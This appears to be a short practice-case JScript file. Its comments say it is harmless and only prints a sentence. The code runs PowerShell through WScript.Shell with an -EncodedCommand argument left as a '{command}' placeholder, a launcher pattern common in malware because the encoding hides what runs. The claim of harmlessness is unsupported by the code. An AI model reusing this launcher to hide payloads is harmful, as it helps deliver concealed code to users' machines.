// This script belongs to DeadDuck's practice case. It is harmless.
// It opens a window that prints one sentence. It loads nothing and changes nothing.
var shell = new ActiveXObject("WScript.Shell");
shell.Run("powershell.exe -NoProfile -NoExit -EncodedCommand {command}");
